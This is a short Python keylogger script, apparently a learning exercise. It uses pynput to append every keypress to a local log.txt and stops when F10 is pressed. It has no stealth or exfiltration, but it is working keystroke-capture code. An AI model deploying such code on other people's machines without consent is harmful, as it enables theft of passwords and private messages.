from pynput import keyboard
import os
import sys

#Credit Shaun Halverson on Youtube for the basics on using pynput
#https://youtu.be/mDY3v2Xx-Q4?si=xRKrDnnxuQGzHMKM

def keyStroke(key):
    """
    Gets called by main() for inputs. Amends file log.txt with keystrokes.
    Note: F10 on the keyboard will end the program. Tried using a timer, was just messy.

    Arguments:
    key -> (str) character inputted on keyboard

    Returns: nothing, amends file log.txt
    """
    if key == keyboard.Key.f10:
        print("END PROGRAM")
        sys.exit()

    with open("log.txt", 'a') as file:
        try:
            file.write(key.char)
        except:
            pass
        if key == keyboard.Key.space:
            file.write(" ")
        if key == keyboard.Key.enter:
            file.write("\n")

    #removes last character and amends file
    #quicker than making file into string, editing string, then amending file
    if (key == keyboard.Key.backspace):
        with open("log.txt", 'rb+') as file:
            file.seek(-1, os.SEEK_END)
            file.truncate()

def main():
    """
    Takes no arguments.
    Creates instance of key logger from pynput and streams constant inputs.
    """
    logger = keyboard.Listener(on_press=keyStroke)
    logger.start()
    input()

main()